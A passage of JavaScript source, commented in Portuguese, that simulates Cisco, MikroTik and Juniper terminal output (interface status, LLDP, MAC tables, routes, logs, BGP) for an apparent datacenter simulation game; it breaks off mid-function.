/**
 * Terminal simulado: sistemas de rede.
 *  - Cisco IOS XE (Catalyst 9200L, ASR 1001-X) e NX-OS (Nexus 93180YC-FX3)
 *  - MikroTik RouterOS 7 (CRS326, CCR2004, CCR2116)
 *  - Juniper Junos (MX204)
 *
 * Estado das portas, vizinhos LLDP, VLANs, rotas e logs vêm do DCIM. Os
 * comandos de shutdown/disable chamam DCT.sim.dcim.setAdmin — e derrubar a
 * porta errada derruba os clientes (ou a sua própria sessão).
 */
(function () {
  const T = DCT.term;
  const EQ = DCT.data.equipment;
  const D = DCT.data.dcim;
  const U = DCT.util;
  const dcim = () => DCT.sim.dcim;
  const infra = () => DCT.sim.infra;
  const { pad, lpad, table, hash, z2 } = T;

  // ---------------- Dados comuns ----------------
  const ifaces = (dev) => dcim().interfaces(dev);
  const cat = (d) => EQ[d.model].category;
  const LONG = { Gi: 'GigabitEthernet', Te: 'TenGigabitEthernet', Eth: 'Ethernet' };
  const longName = (n) => { const m = n.match(/^([A-Za-z]+)(\d.*)$/); return m && LONG[m[1]] ? LONG[m[1]] + m[2] : n; };
  const splitName = (n) => { const m = n.toLowerCase().match(/^([a-z-]+?)(\d.*)$/); return m ? [m[1], m[2]] : [n.toLowerCase(), '']; };
  /** Aceita gi1/0/5, g1/0/5, GigabitEthernet1/0/5, "gi 1/0/5", eth1/5, e1/5, ether5, xe-0/1/0… */
  function findIface(dev, text) {
    const t = String(text || '').replace(/\s+/g, '').toLowerCase();
    if (!t) return null;
    const [tp, tn] = splitName(t);
    for (const i of ifaces(dev)) {
      const n = i.name.toLowerCase(), l = longName(i.name).toLowerCase();
      if (t === n || t === l) return i;
      const [np, nn] = splitName(n), [lp] = splitName(l);
      if (tn && tn === nn && tp && (lp.startsWith(tp) || np.startsWith(tp))) return i;
    }
    return null;
  }
  const devName = (state, id) => { const d = infra().deviceById(state, id); return d ? d.name : '?'; };
  function peerLabel(state, ps) {
    if (ps.circuit) return (ps.circuit === 'primary' ? D.providers.primary : D.providers.redundant) + ' (circuito ' + (ps.circuit === 'primary' ? 'principal' : 'redundante') + ')';
    if (!ps.peer) return '';
    return devName(state, ps.peer.dev) + ' ' + ps.peer.iface;
  }
  function portVlan(state, ps) {
    if (ps.circuit) return 'routed';
    if (!ps.peer) return '1';
    const pd = infra().deviceById(state, ps.peer.dev);
    const pi = dcim().ifaceOf(pd, ps.peer.iface);
    if (pi && pi.mgmt) return '10';
    return 'trunk';
  }
  function xcvr(ifc, ps, style) {
    if (ifc.media === 'copper') return style === 'cisco' ? '10/100/1000BaseTX' : 'RJ45';
    if (!ps.cable && !ps.circuit) return 'Not Present';
    const dac = ps.cable && ps.cable.type === 'dac';
    if (ifc.mbps >= 100000) return dac ? 'QSFP-100G-CU1M' : 'QSFP-100G-SR4-S';
    if (ifc.mbps >= 25000) return dac ? 'SFP-H25G-CU1M' : 'SFP-25G-SR-S';
    if (ifc.mbps >= 10000) return dac ? 'SFP-H10GB-CU1M' : 'SFP-10G-SR';
    return ps.circuit ? 'GLC-LH-SMD' : 'GLC-SX-MMD';
  }
  const speedTxt = (mbps) => (mbps >= 1000 ? mbps / 1000 + 'G' : mbps + 'M');

  /** Redes/IPs do equipamento: gateways (roteador), IP de gerência (switch), WAN. */
  function l3(state, dev) {
    const out = [];
    const ipam = state.ipam;
    const prefixOf = (id) => ipam.prefixes.find((p) => p.id === id);
    if (cat(dev) === 'router') {
      const mine = ipam.ips.filter((i) => i.role === 'gateway' && i.dev === dev.id);
      for (const ip of mine) {
        const p = prefixOf(ip.prefixId);
        if (!p) continue;
        out.push({ net: p.prefix, ip: ip.address, len: ip.len, vid: p.vlan || (p.role === 'public' ? 30 : null), role: p.role, name: p.vlan ? 'vlan' + p.vlan : 'public' });
      }
      const holdsLan = mine.some((i) => ipam.prefixes.some((p) => p.id === i.prefixId && p.role === 'mgmt'));
      if (holdsLan) {
        for (const p of ipam.prefixes.filter((x) => x.role === 'tenant' || (x.role === 'public' && x.source !== 'isp'))) {
          const pp = dcim().parsePrefix(p.prefix);
          out.push({ net: p.prefix, ip: dcim().n2ip(pp.net + 1), len: pp.len, vid: p.vlan || 30, role: p.role, name: p.vlan ? 'vlan' + p.vlan : 'public' });
        }
      }
      if (state.isp.term && state.isp.term.dev === dev.id) out.push({ net: '192.0.2.0/30', ip: '192.0.2.2', len: 30, wan: 'primary', iface: state.isp.term.iface, nh: '192.0.2.1', as: 64500 });
      if (state.isp.redundantTerm && state.isp.redundantTerm.dev === dev.id) out.push({ net: '192.0.2.4/30', ip: '192.0.2.6', len: 30, wan: 'redundant', iface: state.isp.redundantTerm.iface, nh: '192.0.2.5', as: 64501 });
    } else {
      const m = T.mgmtIp(state, dev);
      if (m) out.push({ net: '10.0.0.0/24', ip: m, len: 24, vid: 10, role: 'mgmt', name: 'vlan10' });
    }
    return out;
  }
  function vlanList(state) {
    return state.ipam.vlans.slice().sort((a, b) => a.vid - b.vid);
  }
  function upHours(state, dev) { return Math.max(0, state.time.hour - (dev.bootAt != null ? dev.bootAt : state.time.hour)); }
  function ciscoUptime(state, dev, secs) {
    const h = upHours(state, dev);
    const w = Math.floor(h / 168), d = Math.floor((h % 168) / 24), hh = h % 24, mm = Math.floor(secs / 60);
    return (w ? w + (w === 1 ? ' week, ' : ' weeks, ') : '') + (d ? d + (d === 1 ? ' day, ' : ' days, ') : '') + hh + (hh === 1 ? ' hour, ' : ' hours, ') + mm + ' minutes';
  }
  function macTable(state, dev) {
    const rows = [];
    for (const i of ifaces(dev)) {
      const ps = T.portStatus(state, dev, i.name);
      if (ps.st !== 'connected' || !ps.peer) continue;
      const pd = infra().deviceById(state, ps.peer.dev);
      const pi = dcim().ifaceOf(pd, ps.peer.iface);
      const vend = cat(pd) === 'server' ? (pi.mgmt ? EQ[pd.model].vendor : pi.mbps >= 25000 ? 'Mellanox' : pi.name.startsWith('eno') ? EQ[pd.model].vendor : 'Intel') : EQ[pd.model].vendor;
      rows.push({ vlan: pi.mgmt ? 10 : cat(pd) === 'server' ? 20 : 10, mac: T.mac(pd.id + (pi.mgmt ? 'bmc' : pi.name), vend), port: i.name });
      if (cat(pd) === 'server' && !pi.mgmt) {
        for (const c of DCT.sim.vms.ofHost(state, pd.id)) if (DCT.sim.vms.state(state, c) !== 'shut off') rows.push({ vlan: c.vlan, mac: T.mac('vm' + c.id, 'QEMU'), port: i.name });
      }
    }
    return rows;
  }
  function neighbors(state, dev) {
    const out = [];
    for (const i of ifaces(dev)) {
      const ps = T.portStatus(state, dev, i.name);
      if (ps.st !== 'connected' || !ps.peer) continue;
      const pd = infra().deviceById(state, ps.peer.dev);
      const pi = dcim().ifaceOf(pd, ps.peer.iface);
      const sys = pi.mgmt ? T.bmcName(pd) : T.hostName(pd);
      const caps = cat(pd) === 'router' ? 'R' : cat(pd) === 'switch' ? 'B' : pi.mgmt ? 'O' : 'S';
      const platform = pi.mgmt ? 'BMC' : { linux: T.linux.distroOf(pd), windows: 'Windows Server 2025', routeros: 'MikroTik RouterOS 7.16.1', iosxe: 'Cisco IOS XE 17.9.5', nxos: 'Cisco NX-OS 10.3(4a)', junos: 'Juniper Junos 23.4R2' }[T.osOf(pd)];
      out.push({ local: i.name, sys, port: ps.peer.iface, caps, platform, ip: pi.mgmt ? T.mgmtIp(state, pd) : T.primaryIp(state, pd), mac: T.mac(pd.id + (pi.mgmt ? 'bmc' : pi.name), EQ[pd.model].vendor), board: EQ[pd.model].name });
    }
    return out;
  }
  /** Linhas de log de um equipamento de rede no formato de cada SO. */
  function logLines(state, dev, os) {
    const out = [];
    const vendorFmt = (e, i, msgs) => msgs.forEach((m, k) => out.push({ h: e.h, s: T.evSec(e, i) + k, m, bad: /down|ERR|disabl|fail|lost|BLOCK/i.test(m) }));
    (state.syslog[dev.id] || []).forEach((e, i) => {
      const L = e.iface ? longName(e.iface) : '';
      const peer = e.peer ? devName(state, e.peer) : '';
      const n = e.info != null && !isNaN(+e.info) ? +e.info + 1 : 1;
      let msgs = [];
      if (os === 'iosxe') {
        msgs = {
          'link-down': ['%LINK-3-UPDOWN: Interface ' + L + ', changed state to down', '%LINEPROTO-5-UPDOWN: Line protocol on Interface ' + L + ', changed state to down'],
          'link-up': ['%LINK-3-UPDOWN: Interface ' + L + ', changed state to up', '%LINEPROTO-5-UPDOWN: Line protocol on Interface ' + L + ', changed state to up'],
          'admin-down': ['%SYS-5-CONFIG_I: Configured from console by admin on vty0 (' + T.NOC.ip + ')', '%LINK-5-CHANGED: Interface ' + L + ', changed state to administratively down', '%LINEPROTO-5-UPDOWN: Line protocol on Interface ' + L + ', changed state to down'],
          'admin-up': ['%SYS-5-CONFIG_I: Configured from console by admin on vty0 (' + T.NOC.ip + ')', '%LINK-3-UPDOWN: Interface ' + L + ', changed state to up', '%LINEPROTO-5-UPDOWN: Line protocol on Interface ' + L + ', changed state to up'],
          errdisable: ['%SPANTREE-2-BLOCK_BPDUGUARD: Received BPDU on port ' + L + ' with BPDU Guard enabled. Disabling port.', '%PM-4-ERR_DISABLE: bpduguard error detected on ' + e.iface + ', putting ' + e.iface + ' in err-disable state'],
          'hw:psu_input': ['%PLATFORM_ENV-1-FRU_PS_FAILED: Power supply ' + n + ' has failed or lost AC input'],
          'ok:psu_input': ['%PLATFORM_ENV-6-PS_OK: Power supply ' + n + ' input restored'],
        }[e.ev] || [];
      } else if (os === 'nxos') {
        msgs = {
          'link-down': ['%ETHPORT-5-IF_DOWN_LINK_FAILURE: Interface ' + L + ' is down (Link failure)'],
          'link-up': ['%ETHPORT-5-IF_UP: Interface ' + L + ' is up in mode trunk'],
          'admin-down': ['%ETHPORT-5-IF_DOWN_CFG_CHANGE: Interface ' + L + ' is down(Config change)', '%ETHPORT-5-IF_DOWN_ADMIN_DOWN: Interface ' + L + ' is down (Administratively down)'],
          'admin-up': ['%ETHPORT-5-IF_UP: Interface ' + L + ' is up in mode trunk'],
          errdisable: ['%STP-2-BLOCK_BPDUGUARD: Received BPDU on port ' + L + ' with BPDU Guard enabled. Disabling port.', '%ETHPORT-5-IF_DOWN_ERROR_DISABLED: Interface ' + L + ' is down (Error disabled. Reason:BPDUGuard)'],
          'hw:psu_input': ['%PLATFORM-2-PS_FAIL: Power supply ' + n + ' failed or shut down (Serial number ' + T.code('ps' + dev.id + n, 11) + ')'],
          'ok:psu_input': ['%PLATFORM-2-PS_OK: Power supply ' + n + ' ok (Serial number ' + T.code('ps' + dev.id + n, 11) + ')'],
        }[e.ev] || [];
      } else if (os === 'routeros') {
        msgs = {
          'link-down': ['interface,info ' + e.iface + ' link down'],
          'link-up': ['interface,info ' + e.iface + ' link up (speed ' + speedTxt(dcim().ifaceOf(dev, e.iface) ? dcim().ifaceOf(dev, e.iface).mbps : 1000) + ', full duplex)'],
          'admin-down': ['system,info device changed by ssh:admin@' + T.NOC.ip + '/action:' + (100 + i) + ' (/interface disable ' + e.iface + ')'],
          'admin-up': ['system,info device changed by ssh:admin@' + T.NOC.ip + '/action:' + (100 + i) + ' (/interface enable ' + e.iface + ')', 'interface,info ' + e.iface + ' link up'],
          errdisable: ['interface,warning ' + e.iface + ' loop detected (loop-protect), port disabled'],
          'hw:psu_input': ['system,error,critical power supply psu' + n + ' input voltage lost'],
          'ok:psu_input': ['system,info power supply psu' + n + ' input voltage restored'],
        }[e.ev] || [];
      } else if (os === 'junos') {
        const idx = 500 + (ifaces(dev).findIndex((x) => x.name === e.iface) + 1);
        msgs = {
          'link-down': ['mib2d[2390]: SNMP_TRAP_LINK_DOWN: ifIndex ' + idx + ', ifAdminStatus up(1), ifOperStatus down(2), ifName ' + e.iface],
          'link-up': ['mib2d[2390]: SNMP_TRAP_LINK_UP: ifIndex ' + idx + ', ifAdminStatus up(1), ifOperStatus up(1), ifName ' + e.iface],
          'admin-down': ["mgd[4122]: UI_COMMIT: User 'admin' requested 'commit' operation (comment: none)", 'mib2d[2390]: SNMP_TRAP_LINK_DOWN: ifIndex ' + idx + ', ifAdminStatus down(2), ifOperStatus down(2), ifName ' + e.iface],
          'admin-up': ["mgd[4122]: UI_COMMIT: User 'admin' requested 'commit' operation (comment: none)", 'mib2d[2390]: SNMP_TRAP_LINK_UP: ifIndex ' + idx + ', ifAdminStatus up(1), ifOperStatus up(1), ifName ' + e.iface],
          'hw:psu_input': ['chassisd[2041]: CHASSISD_PSU_INPUT_BAD: PEM ' + (n - 1) + ' input failure'],
          'ok:psu_input': ['chassisd[2041]: CHASSISD_PSU_OK: PEM ' + (n - 1) + ' input restored'],
        }[e.ev] || [];
      }
      void peer;
      vendorFmt(e, i, msgs);
    });
    out.sort((a, b) => a.h - b.h || a.s - b.s);
    return out;
  }

  // ---------------- Parser de palavras-chave (abreviações) ----------------
  /** Casa uma palavra com a lista: exata ou prefixo único. Retorna palavra | null | '?' (ambíguo). */
  function kw(word, list) {
    if (word == null) return null;
    const w = word.toLowerCase();
    if (list.includes(w)) return w;
    const m = list.filter((x) => x.startsWith(w));
    return m.length === 1 ? m[0] : m.length > 1 ? '?' : null;
  }

  // =====================================================================
  //  Cisco IOS XE / NX-OS
  // =====================================================================
  function ciscoPromptSuffix(ctx) {
    if (ctx.mode === 'config') return '(config)#';
    if (ctx.mode === 'config-if') return '(config-if)#';
    return '#';
  }
  function ciscoErr(env, line, bad, prompt) {
    const idx = Math.max(0, line.toLowerCase().lastIndexOf(String(bad).toLowerCase()));
    env.out(' '.repeat(prompt.length + idx) + '^', 'err');
    env.err("% Invalid input detected at '^' marker.");
    env.out('');
  }
  const SHOW_IOS = ['version', 'inventory', 'interfaces', 'ip', 'lldp', 'cdp', 'vlan', 'mac', 'environment', 'logging', 'clock', 'running-config', 'errdisable', 'bgp'];
  const SHOW_NX = ['version', 'inventory', 'interface', 'ip', 'lldp', 'cdp', 'vlan', 'mac', 'environment', 'logging', 'clock', 'running-config', 'bgp'];

  function ciscoStatusRows(env, nx, filter) {
    const { state, dev } = env;
    return ifaces(dev).map((i) => {
      const ps = T.portStatus(state, dev, i.name);
      const st = ps.st === 'connected' ? 'connected' : ps.st === 'disabled' ? 'disabled' : ps.st === 'err-disabled' ? 'err-disabled' : 'notconnect';
      return { i, ps, st, desc: peerLabel(state, ps).slice(0, 18), vlan: portVlan(state, ps) };
    }).filter((r) => !filter || r.st === filter);
  }
  function showIntStatus(env, nx, filter) {
    const rows = ciscoStatusRows(env, nx, filter).map((r) => [r.i.name, r.desc, nx ? (r.st === 'connected' ? 'connected' : r.st === 'err-disabled' ? 'errDisabled' : r.st === 'disabled' ? 'disabled' : 'notconnec') : r.st, r.vlan, r.st === 'connected' ? 'full' : 'auto', r.st === 'connected' ? (nx ? speedTxt(r.ps.mbps) : (r.i.media === 'copper' ? 'a-' : '') + (r.ps.mbps >= 1000 ? r.ps.mbps / 1000 + 'G' : r.ps.mbps)).replace(/^a-1G$/, 'a-1000') : 'auto', xcvr(r.i, r.ps, 'cisco')]);
    if (filter && !rows.length) return;
    const lines = table(['Port', 'Name', 'Status', 'Vlan', 'Duplex', 'Speed', 'Type'], rows, null, 1);
    if (nx) { env.out('-'.repeat(lines[0].length)); }
    lines.forEach((l, k) => env.out(l, k === 0 ? 'b' : /err-?[dD]isabled/.test(l) ? 'err' : /disabled/.test(l) ? 'warn' : null));
    if (nx) env.out('-'.repeat(lines[0].length));
  }
  function showNxBrief(env) {
    const rows = ciscoStatusRows(env, true).map((r) => [r.i.name, r.vlan === 'trunk' || r.vlan === 'routed' ? '1' : r.vlan, 'eth', r.vlan === 'trunk' ? 'trunk' : 'access', r.st === 'connected' ? 'up' : 'down', r.st === 'connected' ? 'none' : r.st === 'err-disabled' ? 'ErrDisabled' : r.st === 'disabled' ? 'Administratively down' : 'Link not connected', (r.st === 'connected' ? speedTxt(r.ps.mbps) : 'auto') + '(D)', '--']);
    const head = ['Ethernet', 'VLAN', 'Type', 'Mode', 'Status', 'Reason', 'Speed', 'Port'];
    const lines = table(head, rows, null, 2);
    env.out('-'.repeat(lines[0].length));
    env.out(lines[0].replace(/Port$/, 'Port'));
    env.out(pad('Interface', lines[0].length - 4) + 'Ch #');
    env.out('-'.repeat(lines[0].length));
    lines.slice(1).forEach((l) => env.out(l, /ErrDisabled/.test(l) ? 'err' : /Administratively/.test(l) ? 'warn' : null));
  }
  function showIpIntBrief(env, nx) {
    const { state, dev } = env;
    const rows = [];
    for (const n of l3(state, dev)) {
      if (n.wan) continue;
      rows.push([(nx ? 'Vlan' : cat(dev) === 'router' ? 'BDI' : 'Vlan') + (n.vid || 30), n.ip, 'YES', 'NVRAM', 'up', 'up']);
    }
    for (const i of ifaces(dev)) {
      const ps = T.portStatus(state, dev, i.name);
      const wan = l3(state, dev).find((x) => x.wan && x.iface === i.name);
      const st = ps.st === 'disabled' ? 'administratively down' : ps.st === 'connected' ? 'up' : 'down';
      rows.push([longName(i.name), wan ? wan.ip : 'unassigned', 'YES', wan ? 'NVRAM' : 'unset', st, ps.st === 'connected' ? 'up' : 'down']);
    }
    if (nx) {
      env.out('IP Interface Status for VRF "default"(1)');
      return env.lines(table(['Interface', 'IP Address', 'Interface Status'], rows.filter((r) => r[1] !== 'unassigned').map((r) => [r[0], r[1], 'protocol-' + r[5] + '/link-' + r[5] + '/admin-' + (r[4].startsWith('admin') ? 'down' : 'up')]), null, 2));
    }
    table(['Interface', 'IP-Address', 'OK?', 'Method', 'Status', 'Protocol'], rows, null, 1).forEach((l, k) => env.out(l, k === 0 ? 'b' : /administratively/.test(l) ? 'warn' : null));
  }
  function showIntDetail(env, ifc, nx) {
    const { state, dev } = env;
    const ps = T.portStatus(state, dev, ifc.name);
    const L = longName(ifc.name);
    const st = ps.st === 'connected' ? 'up' : ps.st === 'disabled' ? 'administratively down' : 'down';
    const extra = ps.st === 'err-disabled' ? ' (err-disabled)' : ps.st === 'notconnect' ? ' (notconnect)' : '';
    const mac = T.mac(dev.id + ifc.name, 'Cisco');
    const load = Math.round(255 * Math.min(1, ((env.snap.net.cableLoad[ps.cable && ps.cable.id] || 0) / Math.max(1, ps.mbps))));
    const pk = (k) => (hash(dev.id + ifc.name + k + state.time.hour) % 90000) + (ps.st === 'connected' ? 100000 : 0);
    if (nx) {
      env.out(L + ' is ' + (st === 'up' ? 'up' : 'down') + (ps.st === 'err-disabled' ? ' (ErrDisabled)' : ps.st === 'disabled' ? ' (Administratively down)' : ps.st === 'notconnect' ? ' (Link not connected)' : ''), st === 'up' ? 'ok' : 'err');
      env.lines(['admin state is ' + (ps.st === 'disabled' ? 'down' : 'up') + ', Dedicated Interface', '  Hardware: 100/1000/10000/25000 Ethernet, address: ' + mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6') + ' (bia ' + mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6') + ')', '  Description: ' + (peerLabel(state, ps) || '--'), '  MTU 9216 bytes, BW ' + ps.mbps * 1000 + ' Kbit , DLY 10 usec', '  reliability 255/255, txload ' + load + '/255, rxload ' + Math.round(load * 0.3) + '/255', '  full-duplex, ' + speedTxt(ps.mbps) + 'b/s, media type is ' + speedTxt(ifc.mbps), '  ' + pk('rx') + ' input packets  ' + pk('tx') + ' output packets', '  0 input error  0 CRC  0 output error']);
      return;
    }
    env.out(L + ' is ' + st + ', line protocol is ' + (st === 'up' ? 'up (connected)' : 'down' + extra), st === 'up' ? 'ok' : 'err');
    env.lines(['  Hardware is ' + (ifc.media === 'copper' ? 'Gigabit Ethernet' : 'Ten Gigabit Ethernet') + ', address is ' + mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6') + ' (bia ' + mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6') + ')', '  Description: ' + (peerLabel(state, ps) || ''), '  MTU 9198 bytes, BW ' + ps.mbps * 1000 + ' Kbit/sec, DLY 10 usec,', '     reliability 255/255, txload ' + load + '/255, rxload ' + Math.round(load * 0.3) + '/255', '  Encapsulation ARPA, loopback not set', '  Full-duplex, ' + (ps.mbps >= 1000 ? ps.mbps / 1000 + 'Gb/s' : ps.mbps + 'Mb/s') + ', media type is ' + xcvr(ifc, ps, 'cisco'), '  input flow-control is off, output flow-control is unsupported', '  5 minute input rate ' + Math.round(load * 0.3 * ps.mbps * 15.6) + ' bits/sec', '  5 minute output rate ' + Math.round(load * ps.mbps * 15.6) + ' bits/sec', '     ' + pk('rx') + ' packets input, ' + pk('rx') * 812 + ' bytes, 0 no buffer', '     0 input errors, 0 CRC, 0 frame, 0 overrun, 0 ignored', '     ' + pk('tx') + ' packets output, ' + pk('tx') * 1044 + ' bytes, 0 underruns', '     0 output errors, 0 collisions, ' + (hash(dev.id + ifc.name) % 4) + ' interface resets']);
  }
  function ciscoVersion(env, nx) {
    const { state, dev } = env;
    const m = EQ[dev.model];
    const up = ciscoUptime(state, dev, env.session.secs);
    if (nx) {
      return env.lines(['Cisco Nexus Operating System (NX-OS) Software', 'TAC support: http://www.cisco.com/tac', '', 'Software', '  BIOS: version 05.47', '  NXOS: version 10.3(4a) [Maintenance Release]', '  NXOS image file is: bootflash:///nxos64-cs.10.3.4a.M.bin', '', 'Hardware', '  cisco Nexus9000 C93180YC-FX3 Chassis', '  Intel(R) Xeon(R) CPU D-1528 @ 1.90GHz with 32835796 kB of memory.', '  Processor Board ID ' + T.serial(dev), '', '  Device name: ' + dev.name, '  bootflash:  115805708 kB', 'Kernel uptime is ' + up.replace(/ weeks?, /, ' week(s), ').replace(/ hours?, /, ' hour(s), ').replace(/ minutes/, ' minute(s)')]);
    }
    const asr = dev.model === 'rt_asr1001x';
    env.lines(['Cisco IOS XE Software, Version 17.09.05', 'Cisco IOS Software [Cupertino], ' + (asr ? 'ASR1000 Software (X86_64_LINUX_IOSD-UNIVERSALK9-M)' : 'Catalyst L3 Switch Software (CAT9K_LITE_IOSXE)') + ', Version 17.9.5, RELEASE SOFTWARE (fc3)', 'Technical Support: http://www.cisco.com/techsupport', 'Copyright (c) 1986-2024 by Cisco Systems, Inc.', '', 'ROM: IOS-XE ROMMON', dev.name + ' uptime is ' + up, 'Uptime for this control processor is ' + up, 'System returned to ROM by Reload Command', 'System image file is "flash:packages.conf"', '', 'cisco ' + (asr ? 'ASR1001-X (1NG) processor (revision 1NG) with 3716846K/6147K bytes of memory.' : 'C9200L-48T-4X (ARM64) processor with 600549K/3071K bytes of memory.'), 'Processor board ID ' + T.serial(dev), ifaces(dev).filter((i) => i.mbps === 1000).length + ' Gigabit Ethernet interfaces', ifaces(dev).filter((i) => i.mbps === 10000).length + ' Ten Gigabit Ethernet interfaces', '', 'Configuration register is 0x102']);
    void m;
  }
  function ciscoInventory(env, nx) {
    const { state, dev } = env;
    const m = EQ[dev.model];
    const pid = { sw_c9200l: 'C9200L-48T-4X', rt_asr1001x: 'ASR1001-X', sw_n93180: 'N9K-C93180YC-FX3' }[dev.model];
    const out = ['NAME: "' + (nx ? 'Chassis' : pid.startsWith('C9') ? 'c92xxL Stack' : 'Chassis') + '", DESCR: "' + m.name + '"', 'PID: ' + pad(pid, 18) + ', VID: V02  , SN: ' + T.serial(dev), ''];
    const feeds = dev.feeds || dcim().feedsOf(dev);
    feeds.forEach((f, k) => out.push('NAME: "Power Supply Module ' + k + '", DESCR: "' + (nx ? 'Nexus 650W AC PS' : 'Cisco 600W AC Power Supply') + '"', 'PID: ' + pad(nx ? 'NXA-PAC-650W-PE' : 'PWR-C5-600WAC', 18) + ', VID: V01  , SN: ' + T.code('ps' + dev.id + k, 11), ''));
    for (const i of ifaces(dev)) {
      const ps = T.portStatus(state, dev, i.name);
      if (i.media === 'copper' || (!ps.cable && !ps.circuit)) continue;
      out.push('NAME: "' + longName(i.name) + '", DESCR: "' + xcvr(i, ps, 'cisco') + '"', 'PID: ' + pad(xcvr(i, ps, 'cisco'), 18) + ', VID: V01  , SN: ' + T.code('x' + dev.id + i.name, 11), '');
    }
    env.lines(out);
  }
  function ciscoEnv(env, nx) {
    const { state, dev } = env;
    const feeds = dev.feeds || dcim().feedsOf(dev);
    const tripped = dcim().trippedFeeds(state, dev.rackId);
    const inlet = Math.round(env.snap.rackInlet[dev.rackId] || 22);
    const ps = feeds.map((f, k) => [String(k), nx ? 'NXA-PAC-650W-PE' : 'PWR-C5-600WAC', T.code('ps' + dev.id + k, 11), tripped.includes(f) ? 'No Input Power' : 'OK', 'Good', 'Good', '600']);
    env.out('Fan Status:', 'b');
    env.lines(['Switch FAN Speed State Airflow direction', '1      1     ' + (4800 + inlet * 40) + '  OK     Front to Back', '1      2     ' + (4750 + inlet * 40) + '  OK     Front to Back']);
    env.out('');
    env.out('Power Supply:', 'b');
    table(['PS', 'PID', 'Serial#', 'Status', 'Sys Pwr', 'PoE Pwr', 'Watts'], ps, null, 2).forEach((l) => env.out(l, /No Input/.test(l) ? 'err' : null));
    env.out('');
    env.out('Temperature:', 'b');
    env.lines(['Sensor            Location  State    Reading   Threshold(Minor/Major/Critical)', 'Inlet             1         ' + (inlet >= 35 ? 'Major  ' : 'GREEN  ') + '  ' + inlet + ' Celsius  46/56/125', 'HotSpot           1         GREEN     ' + (inlet + 21) + ' Celsius  105/110/125']);
  }
  function ciscoLldp(env, nx) {
    const { state, dev } = env;
    const nb = neighbors(state, dev);
    env.lines(['Capability codes:', '    (R) Router, (B) Bridge, (T) Telephone, (C) DOCSIS Cable Device', '    (W) WLAN Access Point, (P) Repeater, (S) Station, (O) Other', '']);
    const rows = nb.map((n) => [n.sys.slice(0, 20), n.local, '120', n.caps, n.port]);
    env.lines(table(['Device ID', nx ? 'Local Intf' : 'Local Intf', 'Hold-time', 'Capability', 'Port ID'], rows, null, 2));
    env.out('');
    env.out('Total entries displayed: ' + nb.length);
  }
  function ciscoVlan(env) {
    const { state, dev } = env;
    const ports = ifaces(dev).filter((i) => !T.portStatus(state, dev, i.name).peer);
    env.lines(table(['VLAN', 'Name', 'Status', 'Ports'], [['1', 'default', 'active', ports.slice(0, 4).map((p) => p.name).join(', ') + (ports.length > 4 ? ', …' : '')]].concat(vlanList(state).map((v) => [String(v.vid), v.name.slice(0, 32), 'active', '']), null, 1)));
  }
  function ciscoMac(env, nx) {
    const rows = macTable(env.state, env.dev).map((r) => (nx ? ['*', String(r.vlan), r.mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6'), 'dynamic', '0', 'F', 'F', r.port] : [String(r.vlan), r.mac.replace(/(..):(..):(..):(..):(..):(..)/, '$1$2.$3$4.$5$6'), 'DYNAMIC', r.port]));
    if (nx) env.lines(['Legend:', '        * - primary entry, G - Gateway MAC, (R) - Routed MAC, O - Overlay MAC']);
    else env.lines(['          Mac Address Table', '-------------------------------------------', '']);
    env.lines(table(nx ? ['', 'VLAN', 'MAC Address', 'Type', 'age', 'Secure', 'NTFY', 'Ports'] : ['Vlan', 'Mac Address', 'Type', 'Ports'], rows, null, 4));
    if (!nx) env.out('Total Mac Addresses for this criterion: ' + rows.length);
  }
  function ciscoRoute(env, nx) {
    const { state, dev } = env;
    const nets = l3(state, dev);
    const wan = nets.find((n) => n.wan === 'primary' && T.portStatus(state, dev, n.iface).st === 'connected') || nets.find((n) => n.wan === 'redundant' && T.portStatus(state, dev, n.iface).st === 'connected');
    if (nx) env.lines(['IP Route Table for VRF "default"', "'*' denotes best ucast next-hop", '']);
    else env.lines(['Codes: L - local, C - connected, S - static, R - RIP, M - mobile, B - BGP', '       D - EIGRP, EX - EIGRP external, O - OSPF, IA - OSPF inter area', '       * - candidate default, U - per-user static route', '']);
    const gw = cat(dev) === 'router' ? (wan ? wan.nh : null) : '10.0.0.1';
    if (!nx) env.out(gw ? 'Gateway of last resort is ' + gw + ' to network 0.0.0.0' : 'Gateway of last resort is not set', gw ? null : 'warn');
    if (!nx) env.out('');
    if (gw) env.out(nx ? '0.0.0.0/0, ubest/mbest: 1/0\n    *via ' + gw + ', [1/0], static' : (cat(dev) === 'router' ? 'B*    ' : 'S*    ') + '0.0.0.0/0 [' + (cat(dev) === 'router' ? '20/0' : '1/0') + '] via ' + gw);
    for (const n of nets) {
      if (n.wan && T.portStatus(state, dev, n.iface).st !== 'connected') continue;
      const ifn = n.wan ? longName(n.iface) : (cat(dev) === 'router' ? 'BDI' : 'Vlan') + (n.vid || 30);
      if (nx) env.out(n.net + ', ubest/mbest: 1/0, attached\n    *via ' + n.ip + ', ' + ifn + ', [0/0], direct');
      else env.lines(['C        ' + n.net + ' is directly connected, ' + ifn, 'L        ' + n.ip + '/32 is directly connected, ' + ifn]);
    }
  }
  function bgpSummary(env, style) {
    const { state, dev } = env;
    const wans = l3(state, dev).filter((n) => n.wan);
    if (!wans.length) {
      if (style === 'junos') return env.err('BGP is not running');
      return env.err('% BGP not active');
    }
    const upH = upHours(state, dev);
    const rows = wans.map((w) => {
      const up = T.portStatus(state, dev, w.iface).st === 'connected';
      return { w, up, t: up ? Math.floor(upH / 24) + 'd' + z2(upH % 24) + 'h' : 'never' };
    });
    if (style === 'junos') {
      env.lines(['Threading mode: BGP I/O', 'Default eBGP mode: advertise - accept, receive - accept', 'Groups: ' + rows.length + ' Peers: ' + rows.length + ' Down peers: ' + rows.filter((r) => !r.up).length, 'Table          Tot Paths  Act Paths Suppressed    History Damp State    Pending', 'inet.0                 ' + rows.filter((r) => r.up).length + '          1          0          0          0          0', 'Peer                     AS      InPkt     OutPkt    OutQ   Flaps Last Up/Dwn State|#Active/Received/Accepted/Damped...']);
